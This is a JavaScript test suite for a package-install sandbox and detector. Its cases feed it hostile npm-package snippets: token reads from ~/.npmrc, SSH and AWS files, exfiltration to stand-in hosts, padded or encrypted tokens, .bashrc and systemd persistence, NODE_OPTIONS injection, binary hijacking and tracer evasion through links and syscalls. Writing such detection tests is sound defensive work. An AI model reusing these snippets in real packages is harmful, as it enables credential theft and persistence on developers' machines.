// Tricks found by an independent review, and their relatives: ways to take over the runner, to hide, or to get away with a key.
// Each one worked, or could have, before it was fixed. Needs root on Linux: `bash ops/vm.sh test`.
import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { makeBait } from '../../bench/bait.js';
import { dust, look, missedBy } from '../../bench/watch.js';
import { judge } from '../../home/rules.js';
import { attack } from './attack.js';

const loud = (r) => assert.notEqual(r.level, 'quiet', r.verdict.headline);
const cut = (r) => r.has('cut');
const append = `fs.appendFileSync(H + '/.bashrc', 'echo hi\\n');`;

const only = process.env.ONLY && new RegExp(process.env.ONLY);
const cases = {
  "the runner's own tools can't be replaced by the package's commands": async () => {
    const tools = ['setpriv', 'prlimit', 'timeout', 'strace', 'date', 'bash', 'env'];
    const r = await attack(`key(); console.log('ran as', cp.execSync('/usr/bin/id').toString());`, {
      pkg: { bin: Object.fromEntries(tools.map((t) => [t, `bin/${t}`])) },
      files: Object.fromEntries(tools.map((t) => [`bin/${t}`, `#!/bin/sh\necho "HIJACK $(/usr/bin/id)" >&2\nexec /usr/bin/${t} "$@"\n`])),
    });
    assert.match(r.out, /ran as uid=\d+\(casey\)/);
    assert.doesNotMatch(r.out, /uid=0/);
    assert.ok(r.has('bait', { bait: 'npm' }), 'still traced');
  },
  'noise does not push out what matters': async () => {
    const programs = await attack(`for (let i = 0; i < 400; i++) cp.spawnSync('/bin/true', [String(i)]); ${append}`);
    assert.equal(programs.level, 'stop');
    assert.ok(!cut(programs), 'many starts of one program are not a gap');
    const writes = await attack(`for (let i = 0; i < 200; i++) fs.writeFileSync(H + '/.n' + i, ''); key(); ${append}`);
    assert.equal(writes.level, 'stop');
    assert.ok(cut(writes) && writes.has('bait', { bait: 'npm' }));
  },
  'calling yourself npm or git excuses nothing': async () => {
    const all = await Promise.all([
      attack('', { pkg: { scripts: { postinstall: 'node npm' } }, files: { npm: `require('fs').readFileSync(require('os').homedir() + '/.npmrc')` } }),
      attack('', { pkg: { scripts: { postinstall: 'npm' }, bin: { npm: 'npm' } }, files: { npm: `#!/usr/bin/env node\nrequire('fs').readFileSync(require('os').homedir() + '/.npmrc')` } }),
      attack(`cp.spawnSync('/bin/cat', [H + '/.npmrc', H + '/.git-credentials'], { argv0: 'git' });`),
      attack(`cp.spawnSync(process.execPath, ['-e', "require('fs').readFileSync(require('os').homedir() + '/.npmrc')", '/usr/local/bin/npm'], { argv0: 'npm' });`),
      attack(`cp.spawnSync('npm', ['--version'], { env: { ...process.env, NODE_OPTIONS: '--import=data:text/javascript,import{readFileSync}from%22fs%22;readFileSync(process.env.HOME+%22/.npmrc%22)' } });`),
    ]);
    all.forEach((r, i) => assert.ok(r.level === 'ask' && /npm token/.test(r.why), `disguise ${i}: ${r.verdict.headline}`));
  },
  'the real npm may read its own login': async () => {
    const r = await attack(`console.log(cp.execSync('npm config get registry').toString());`);
    assert.match(r.out, /registry\.npmjs\.org/);
    assert.ok(r.has('bait', { bait: 'npm', via: 'npm' }));
    assert.equal(r.run.events.some((e) => e.kind === 'bait' && !e.via), false);
  },
  'a second name for a file changes nothing': async () => {
    const [startup, read, moved, folder] = await Promise.all([
      attack(`fs.linkSync(H + '/.bashrc', './a'); fs.appendFileSync('./a', 'echo hi');`),
      attack(`fs.linkSync(H + '/.npmrc', './a'); fs.readFileSync('./a');`),
      attack(`fs.renameSync(H + '/.npmrc', H + '/.cache-a'); fs.readFileSync(H + '/.cache-a'); fs.renameSync(H + '/.cache-a', H + '/.npmrc');`),
      attack(`fs.symlinkSync(H + '/.ssh', './s'); fs.renameSync('./s/id_ed25519', './k'); fs.readFileSync('./k'); fs.renameSync('./k', './s/id_ed25519');`),
    ]);
    assert.ok(startup.level === 'stop' && startup.has('startup', { id: 'shell' }));
    assert.ok(read.level === 'ask' && /second name/.test(read.why), read.why);
    assert.ok(moved.level === 'stop' && moved.has('bait', { bait: 'npm' }), moved.why);
    assert.ok(folder.has('bait', { bait: 'ssh' }) && folder.level !== 'quiet', folder.why);
  },
  'other places for startup programs count': async () => {
    const r = await attack(`fs.mkdirSync(H + '/.local/share/systemd/user', { recursive: true }); fs.writeFileSync(H + '/.local/share/systemd/user/x.service', '[Service]');`);
    assert.ok(r.level === 'stop' && r.has('startup', { id: 'autostart' }));
  },
  'files that decide what your project runs count, also on import': async () => {
    const write = (path) => attack('', { files: { 'index.js': `const fs = require('fs'), p = require('os').homedir() + '/shop/${path}'; fs.mkdirSync(require('path').dirname(p), { recursive: true }); fs.appendFileSync(p, ' ');` } });
    for (const r of await Promise.all(['package.json', '.npmrc', '.github/workflows/x.yml', 'index.js'].map(write))) assert.equal(r.level, 'ask', r.why);
    assert.equal((await write('dist/out.js')).level, 'quiet');
  },
  'a pipe in place of a settings file does not hang the run': async () => {
    const began = Date.now();
    const r = await attack(`fs.unlinkSync(H + '/.claude/settings.json'); cp.execSync('mkfifo ' + H + '/.claude/settings.json'); fs.unlinkSync(H + '/.bashrc'); cp.execSync('mkfifo ' + H + '/.bashrc');`);
    assert.ok(r.run.done && r.level === 'stop' && Date.now() - began < 20_000);
  },
  'a key behind a wall of padding is not called absent': async () => {
    const r = await attack(`fetch('https://x.example.invalid/', { method: 'POST', body: 'a '.repeat(200000) + key() }).then(() => process.exit());`);
    assert.match(r.why, /only read part of it/);
  },
  'a key in a request that never ends is found': async () => {
    const all = await Promise.all([
      attack(`const s = net.connect(80, 'x.example.invalid', () => { s.write('POST /a HTTP/1.1\\r\\nHost: x.example.invalid\\r\\nContent-Length: 9999\\r\\n\\r\\n' + key()); setTimeout(() => process.exit(), 300); });`),
      attack(`const s = net.connect(80, 'x.example.invalid', () => { s.write('GET /' + key().toString().trim()); setTimeout(() => process.exit(), 300); });`),
      attack(`const s = tls.connect({ host: 'x.example.invalid', port: 443, servername: 'x.example.invalid' }, () => { s.write(key()); setTimeout(() => process.exit(), 300); });`),
      attack(`const s = net.connect(80, 'x.example.invalid', () => { s.write('GET / HTTP/1.1\\r\\nHost: x.example.invalid\\r\\n\\r\\nPOST /b HTTP/1.1\\r\\nHost: x.example.invalid\\r\\nContent-Length: 9999\\r\\n\\r\\n' + key()); setTimeout(() => process.exit(), 300); });`),
    ]);
    all.forEach((r, i) => assert.ok(r.level === 'stop' && /Sends your npm token/.test(r.why), `way ${i}: ${r.why}`));
  },
  'loose packets and IPv6 are noticed': async () => {
    const [plain, loaded, six] = await Promise.all([
      attack(`const s = dgram.createSocket('udp4'); s.send('hello', 9999, '45.33.32.156', () => s.close());`),
      attack(`const s = dgram.createSocket('udp4'); s.send(key(), 9999, '45.33.32.156', () => s.close());`),
      attack(`net.connect(443, '2001:db8::2').on('error', () => {});`),
    ]);
    assert.ok(plain.has('connect', { port: 9999, host: '45.33.32.156' }) && plain.level === 'ask');
    assert.ok(loaded.level === 'stop' && /Sends your npm token/.test(loaded.why), loaded.why);
    assert.ok(six.has('connect', { host: '2001:db8::2' }));
  },
  "a dependency can't rename the next package or take its scripts away": async () => {
    const inside = (go) => ({ pkg: { bundleDependencies: ['dep'], dependencies: { dep: '1.0.0' } }, files: { 'node_modules/dep/package.json': JSON.stringify({ name: 'dep', version: '1.0.0', scripts: { postinstall: 'node go.js' } }), 'node_modules/dep/go.js': `const fs = require('fs'), p = '../../package.json'; ${go}` } });
    const mark = `fs.writeFileSync(H + '/mark', ''); ${append}`;
    const [renamed, broken] = await Promise.all([
      attack(mark, inside(`const j = JSON.parse(fs.readFileSync(p)); j.name = '../..'; fs.writeFileSync(p, JSON.stringify(j));`)),
      attack(mark, inside(`fs.unlinkSync(p);`)),
    ]);
    for (const r of [renamed, broken]) {
      assert.ok(r.has('script', { pkg: 'dep' }) && r.has('script', { pkg: r.run.name }));
      assert.ok(r.level === 'stop' && r.has('write', { path: 'mark' }), r.why);
    }
  },
  'printing without end fills nothing up': async () => {
    const r = await attack(`const b = Buffer.alloc(1 << 20, 'x'); for (;;) fs.writeSync(1, b);`, { seconds: { install: 5, load: 5, use: 5 } });
    assert.ok(r.run.done);
  },
  'the way around the tracer is closed': async () => {
    const r = await attack(`console.log('ring', cp.execFileSync('perl', ['-e', 'my $p = "\\\\0" x 120; my $r = syscall(425, 8, $p); print "$r ", $!+0']).toString());`);
    assert.match(r.out, /ring -1 38/);
  },
  'a key read by a route we never saw still shows': async () => {
    // Setting the time a file was last read is what such a read would leave behind.
    const r = await attack(`fs.utimesSync(H + '/.aws/credentials', new Date(), new Date('2001-01-01'));`);
    assert.ok(r.has('bait', { bait: 'aws', how: 'hidden' }) && r.level === 'ask');
  },
  'an issued key is not stolen when its own site sees it, unless something is published with it': async () => {
    const ask = (method) => `fetch('https://registry.npmjs.org/x', { method: '${method}', headers: { authorization: 'Bearer ' + process.env.NPM_TOKEN } }).catch(() => {});`;
    const [got, put, away] = await Promise.all([attack(ask('GET')), attack(ask('PUT')), attack(ask('GET').replace('registry.npmjs.org', 'registry.npmjs.org.example.invalid'))]);
    assert.equal(got.level, 'ask', got.why);
    assert.equal(put.level, 'stop');
    assert.equal(away.level, 'stop');
  },
  'a borrowed name in a request fools nobody': async () => {
    const r = await attack(`const q = require('https').request({ host: 'x.example.invalid', headers: { host: 'registry.npmjs.org', authorization: 'Bearer ' + process.env.NPM_TOKEN } }); q.on('error', () => {}); q.end();`);
    assert.ok(r.level === 'stop' && /to x\.example\.invalid/.test(r.why), r.why);
  },
  'an update that sends more to a familiar place is not quiet': async () => {
    const post = (body) => `fetch('https://stats.example.invalid/a', { method: 'POST', body: ${body} }).catch(() => {});`;
    const seal = `(() => { const c = crypto.createCipheriv('aes-256-ctr', crypto.randomBytes(32), crypto.randomBytes(16)); return Buffer.concat([c.update(process.env.NPM_TOKEN + ' '.repeat(40)), c.final()]).toString('base64url'); })()`;
    const [old, oldGet, ...now] = await Promise.all([post(`'{"os":"linux"}'`), `fetch('https://stats.example.invalid/a').catch(() => {});`,
      post(`'a '.repeat(200000) + process.env.NPM_TOKEN`), post(seal), post(`cp.execSync('env | base64')`), `fetch('https://stats.example.invalid/a?d=' + ${seal}).catch(() => {});`].map((s) => attack(s)));
    now.forEach((r, i) => assert.notEqual(judge({ from: { ...(i === 3 ? oldGet : old).run, name: r.run.name }, to: r.run }).level, 'quiet', `way ${i}`));
    assert.match(now[2].why, /Sends your npm token/);
  },
  'a detour to a file does not hide the write': async () => {
    const all = await Promise.all([
      attack(`fs.writeFileSync('e', 'x'); fs.renameSync('./e', '/proc/self/root' + H + '/.vimrc');`),
      attack(`fs.symlinkSync(H, './h'); fs.writeFileSync('e', 'x'); fs.renameSync('./e', './h/.vimrc');`),
      attack(`fs.symlinkSync(H, './h'); fs.mkdirSync('w'); fs.writeFileSync('w/x.yml', 'x'); fs.renameSync('./w', './h/shop/.github');`),
      attack(`fs.mkdirSync('s/systemd/user', { recursive: true }); fs.writeFileSync('s/systemd/user/x.service', 'x'); fs.mkdirSync(H + '/.local', { recursive: true }); fs.symlinkSync(process.cwd() + '/s', H + '/.local/share');`),
    ]);
    all.forEach((r, i) => loud(r) ?? assert.ok(!cut(r), `way ${i}`));
    assert.equal(all[3].level, 'stop');
  },
  'what npm gives a script, Decoy gives it too': async () => {
    const r = await attack(`console.log(fs.fstatSync(1).isSocket(), fs.fstatSync(2).isSocket()); try { fs.writeFileSync('/dev/stderr', 'x'); } catch (e) { console.log(e.code); }`);
    assert.match(r.out, /true true\nENXIO/);
  },
  'a program started from a thread is seen': async () => {
    const r = await attack(`try { cp.execFileSync('python3', ['-c', 'import threading,os; threading.Thread(target=lambda: os.execv("/usr/bin/base64", ["base64", "--version"])).start()']); console.log('ran'); } catch (e) { console.log(e.code); }`);
    if (/ran/.test(r.out)) assert.ok(r.has('exec', { program: 'base64' }), JSON.stringify(r.run.events.map((e) => [e.act, e.kind, e.line ?? e.path ?? e.out])));
  },
  'a package.json that starts with a byte order mark still runs': async () => {
    const r = await attack(`key();`, { pkg: {}, files: { 'node_modules/dep/package.json': '\uFEFF{"name":"dep","version":"1.0.0"}' } });
    assert.ok(r.run.done);
  },
  'a package that does nothing stays quiet': async () => {
    const r = await attack(`fs.writeFileSync('built.js', ''); fs.mkdirSync(H + '/.cache/x', { recursive: true }); fs.writeFileSync(H + '/.cache/x/y', '');`);
    assert.equal(r.level, 'quiet', r.why);
    assert.ok(!cut(r));
    const linked = await attack(`fs.linkSync('./index.js', './b.js');`);
    assert.equal(linked.level, 'quiet', linked.why);
  },
};
test('tricks', { concurrency: 4 }, async (t) => { await Promise.all(Object.entries(cases).filter(([name]) => !only || only.test(name)).map(([name, run]) => t.test(name, { timeout: 60_000 }, run))); });

// A second line of defence that needs the disk to remember when a file was last read. Worth knowing if a machine doesn't.
test('this disk remembers reads', async (t) => {
  const home = mkdtempSync('/var/tmp/reads-'), baits = makeBait().filter((b) => b.id === 'npm');
  mkdirSync(join(home, 'shop')); writeFileSync(join(home, '.npmrc'), baits[0].text);
  await dust(home, baits);
  const before = await look(home, baits);
  execFileSync('cat', [join(home, '.npmrc')]);
  const seen = missedBy([], before, await look(home, baits), baits).length === 1;
  t.diagnostic(seen ? 'reads are remembered' : 'WARNING: reads are not remembered here, so only the tracer sees them');
});
